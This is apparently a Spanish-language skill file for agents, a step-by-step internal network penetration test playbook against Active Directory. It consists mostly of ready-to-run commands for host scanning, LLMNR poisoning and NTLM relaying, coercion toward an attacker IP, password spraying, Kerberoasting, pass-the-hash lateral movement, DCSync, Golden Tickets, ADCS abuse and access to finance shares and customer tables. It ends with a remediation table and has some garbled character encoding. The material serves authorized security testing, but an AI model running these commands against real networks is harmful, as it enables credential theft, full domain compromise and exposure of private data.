---`r`n---
name: prueba-de-penetration-en-red-interna
description: Ejecutar una prueba de penetración en red interna simulando una amenaza interna o un atacante tras una brecha para identificar rutas de movimiento lateral, vectores de escalada de privilegios y exposición de datos sensibles dentro de la red corporativa.
domain: ciberseguridad
subdomain: prueba-de-penetration
tags:
- prueba-interna
- movimiento-lateral
- escalada-de-privilegios
- Responder
- Impacket
- brecha-asumida
- seguridad-redes
d3fend_techniques:
- Análisis de comandos de protocolo de aplicación
- Aislamiento de red
- Análisis de tráfico de red
- Profilación de carga útil cliente-servidor
- Desviación comunitaria del tráfico de red
nist_csf:
- ID.RA-01
- ID.RA-06
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1046
- T1018
- T1021
- T1210
---`r`n# Prueba de Penetración en Red Interna

## Visión General

Una prueba de penetración en red interna simula a un atacante que ya ha obtenido acceso a la red interna o a un empleado malicioso. El tester opera desde una "posición asumida de brecha" — típicamente una estación de trabajo estándar del dominio o un conector de red físico — y intenta movimiento lateral, escalada de privilegios, recolección de credenciales y exfiltración de datos para determinar el alcance de la explosión de un punto de acceso comprometido.

## Cuándo Usar

- Cuando se realizan evaluaciones de seguridad que incluyen pruebas de penetración en red interna
- Cuando se siguen procedimientos de respuesta a incidentes relacionados con eventos de seguridad
- Cuando se realizan actividades de prueba de seguridad programadas o auditorías
- Cuando se validan controles de seguridad mediante pruebas manuales

## Requisitos Previos

- Reglas de Operación firmadas con alcance en red interna
- Acceso a la red: conector Ethernet físico o conexión VPN al VLAN interno
- Credenciales de usuario estándar del dominio (modelo de brecha asumida) o acceso sin autenticación
- Portátil de prueba con Kali Linux, Impacket, Responder, BloodHound
- Coordinación con IT/SOC para monitoreo y contactos de emergencia

> **Aviso Legal:** Esta habilidad es para pruebas de seguridad autorizadas y fines educativos únicamente. Su uso no autorizado contra sistemas que no posee o no tenga permiso escrito para probar es ilegal y puede violar leyes sobre fraude informático.

## Fase 1 — Descubrimiento y Enumeración de Red

### Reconocimiento Inicial de Red

```bash
# Identify your own network position
ip addr show
ip route show
cat /etc/resolv.conf

# ARP scan for live hosts on local subnet
arp-scan --localnet --interface eth0

# Nmap host discovery across internal ranges
nmap -sn 10.0.0.0/8 --exclude 10.0.0.1 -oG internal_hosts.gnmap
nmap -sn 172.16.0.0/12 -oG internal_hosts_172.gnmap
nmap -sn 192.168.0.0/16 -oG internal_hosts_192.gnmap

# Extract live hosts
grep "Status: Up" internal_hosts.gnmap | awk '{print $2}' > live_hosts.txt

# Port scan live hosts â€” top 1000 ports
nmap -sS -sV -T4 -iL live_hosts.txt -oA internal_tcp_scan

# Service-specific scans
nmap -p 445 --open -iL live_hosts.txt -oG smb_hosts.gnmap
nmap -p 3389 --open -iL live_hosts.txt -oG rdp_hosts.gnmap
nmap -p 22 --open -iL live_hosts.txt -oG ssh_hosts.gnmap
nmap -p 1433,3306,5432,1521,27017 --open -iL live_hosts.txt -oG db_hosts.gnmap
```

### Enumeración de Active Directory

```bash
# Enumerate domain information with domain credentials
# Using CrackMapExec / NetExec
netexec smb 10.0.0.0/24 -u 'testuser' -p 'Password123' --shares
netexec smb 10.0.0.0/24 -u 'testuser' -p 'Password123' --users
netexec smb 10.0.0.0/24 -u 'testuser' -p 'Password123' --groups

# LDAP enumeration
ldapsearch -x -H ldap://10.0.0.5 -D "testuser@corp.local" -w "Password123" \
  -b "DC=corp,DC=local" "(objectClass=user)" sAMAccountName memberOf

# Enumerate Group Policy Objects
netexec smb 10.0.0.5 -u 'testuser' -p 'Password123' --gpp-passwords
netexec smb 10.0.0.5 -u 'testuser' -p 'Password123' --lsa

# BloodHound data collection
bloodhound-python -u 'testuser' -p 'Password123' -d corp.local -ns 10.0.0.5 -c all
# Import JSON files into BloodHound GUI for attack path analysis

# Enum4linux-ng for legacy enumeration
enum4linux-ng -A 10.0.0.5 -u 'testuser' -p 'Password123'
```

### Enumeración de Servicios de Red

```bash
# SMB share enumeration
smbclient -L //10.0.0.10 -U 'testuser%Password123'
smbmap -H 10.0.0.10 -u 'testuser' -p 'Password123' -R

# SNMP enumeration
snmpwalk -v2c -c public 10.0.0.1

# DNS zone transfer attempt
dig axfr corp.local @10.0.0.5

# NFS enumeration
showmount -e 10.0.0.15

# MSSQL enumeration
impacket-mssqlclient 'corp.local/testuser:Password123@10.0.0.20' -windows-auth
```

## Fase 2 — Ataques a Credenciales

### Captura de Credenciales de Red

```bash
# Responder â€” LLMNR/NBT-NS/mDNS poisoning
sudo responder -I eth0 -dwPv

# Capture NTLMv2 hashes from Responder logs
cat /usr/share/responder/logs/NTLMv2-*.txt

# mitm6 â€” IPv6 DNS takeover
sudo mitm6 -d corp.local

# ntlmrelayx â€” relay captured credentials
impacket-ntlmrelayx -tf smb_targets.txt -smb2support -socks

# PetitPotam â€” coerce NTLM authentication
python3 PetitPotam.py -u 'testuser' -p 'Password123' -d corp.local \
  attacker_ip 10.0.0.5
```

### Ataques a Contraseñas

```bash
# Crack captured NTLMv2 hashes
hashcat -m 5600 ntlmv2_hashes.txt /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule

# Password spraying (careful with lockout policies)
netexec smb 10.0.0.5 -u users.txt -p 'Spring2025!' --no-bruteforce
netexec smb 10.0.0.5 -u users.txt -p 'Company2025!' --no-bruteforce

# Kerberoasting â€” target service accounts
impacket-GetUserSPNs 'corp.local/testuser:Password123' -dc-ip 10.0.0.5 \
  -outputfile kerberoast_hashes.txt
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt

# AS-REP Roasting â€” target accounts without pre-auth
impacket-GetNPUsers 'corp.local/' -usersfile users.txt -dc-ip 10.0.0.5 \
  -outputfile asrep_hashes.txt
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```

## Fase 3 — Explotación y Movimiento Lateral

### Técnicas de Movimiento Lateral

```bash
# Pass-the-Hash with Impacket
impacket-psexec 'corp.local/admin@10.0.0.30' -hashes :aad3b435b51404eeaad3b435b51404ee:e02bc503339d51f71d913c245d35b50b

# WMI execution
impacket-wmiexec 'corp.local/admin:AdminPass123@10.0.0.30'

# Evil-WinRM for PowerShell remoting
evil-winrm -i 10.0.0.30 -u admin -p 'AdminPass123'

# SMBExec
impacket-smbexec 'corp.local/admin:AdminPass123@10.0.0.30'

# RDP access
xfreerdp /v:10.0.0.30 /u:admin /p:'AdminPass123' /cert-ignore /dynamic-resolution

# SSH pivoting
ssh -D 9050 user@10.0.0.40
proxychains nmap -sT -p 80,443,445,3389 10.10.0.0/24
```

### Escalada de Privilegios

```bash
# Windows privilege escalation
# Check for local admin via token impersonation
meterpreter> getsystem
meterpreter> run post/multi/recon/local_exploit_suggester

# PowerShell-based privesc checks
# Run PowerUp
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"

# Check for unquoted service paths
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows" | findstr /i /v """

# Linux privilege escalation
./linpeas.sh
sudo -l
find / -perm -4000 -type f 2>/dev/null
cat /etc/crontab
```

### Escalada del Dominio

```bash
# DCSync attack (requires replication rights)
impacket-secretsdump 'corp.local/domainadmin:DaPass123@10.0.0.5' -just-dc

# Golden Ticket attack
impacket-ticketer -nthash <krbtgt_hash> -domain-sid S-1-5-21-... -domain corp.local administrator

# Silver Ticket attack
impacket-ticketer -nthash <service_hash> -domain-sid S-1-5-21-... \
  -domain corp.local -spn MSSQL/db01.corp.local administrator

# ADCS exploitation (Certifried, ESC1-ESC8)
certipy find -u 'testuser@corp.local' -p 'Password123' -dc-ip 10.0.0.5
certipy req -u 'testuser@corp.local' -p 'Password123' -target ca01.corp.local \
  -template VulnerableTemplate -ca CORP-CA -upn administrator@corp.local
```

## Fase 4 — Acceso a Datos e Demostración de Impacto

```bash
# Access sensitive file shares
smbclient //10.0.0.10/Finance -U 'domainadmin%DaPass123'
> dir
> get Q4_Financial_Report.xlsx

# Database access
impacket-mssqlclient 'sa:DbPassword123@10.0.0.20'
SQL> SELECT name FROM sys.databases;
SQL> SELECT TOP 10 * FROM customers;

# Extract proof of access (DO NOT exfiltrate real data)
echo "PENTEST-PROOF-INTERNAL-$(date +%Y%m%d)" > /tmp/proof.txt

# Document access chain
# Initial Access -> Responder -> NTLMv2 crack -> Lateral to WS01
# -> Local admin -> Mimikatz -> DA creds -> DCSync -> Full domain compromise
```

## Fase 5 — Informe

### Documentación de Rutas de Ataque

```
Attack Path 1: Domain Compromise via LLMNR Poisoning
  Step 1: LLMNR/NBT-NS poisoning captured NTLMv2 hash (T1557.001)
  Step 2: Hash cracked offline â€” user: jsmith, password: Welcome2025!
  Step 3: jsmith had local admin on WS042 â€” lateral movement via PsExec (T1021.002)
  Step 4: Mimikatz extracted DA credentials from WS042 memory (T1003.001)
  Step 5: DCSync with DA credentials â€” all domain hashes extracted (T1003.006)
  Impact: Complete domain compromise from unauthenticated network position
```

### Matriz de Severidad de Hallazgos

| Hallazgo | CVSS | MITRE ATT&CK | Remediación |
|----------|------|--------------|-------------|
| Envenenamiento LLMNR/NBT-NS | 8.1 | T1557.001 | Deshabilitar LLMNR/NBT-NS mediante GPO |
| Cuentas de servicio kerberoastables | 7.5 | T1558.003 | Usar gMSA, contraseñas de más de 25 caracteres |
| Reutilización de administradores locales | 8.4 | T1078 | Implementar LAPS, contraseñas únicas para administradores locales |
| Contraseñas débiles del dominio | 7.2 | T1110 | Forzar mínimo de 14 caracteres, bloquear contraseñas comunes |
| DCSync sin restricciones | 9.8 | T1003.006 | Auditar derechos de replicación, implementar modelo jerárquico de administradores |

## Referencias a Herramientas

| Herramienta | Propósito |
|-------------|-----------|
| Responder | Envenenamiento LLMNR/NBT-NS/mDNS |
| Impacket | Conjunto de ataques AD (secretsdump, psexec, wmiexec, etc.) |
| BloodHound | Visualización de rutas de ataque en AD |
| NetExec (CrackMapExec) | Enumeración y "spraying" de servicios de red |
| Evil-WinRM | Cliente de remoting PowerShell |
| Certipy | Explotación del servicio de certificados AD |
| Mimikatz | Extracción de credenciales Windows |
| Hashcat | Cracking de hashes de contraseñas |
| Nmap | Escaneo y enumeración de red |
| LinPEAS/WinPEAS | Enumeración para escalada de privilegios |

## Referencias

- Metodología de Prueba Interna Cobalt: https://docs.cobalt.io/methodologies/internal-network/
- MITRE ATT&CK Enterprise: https://attack.mitre.org/matrices/enterprise/
- PTES: http://www.pentest-standard.org/
- Impacket: https://github.com/fortra/impacket
- BloodHound: https://github.com/BloodHoundAD/BloodHound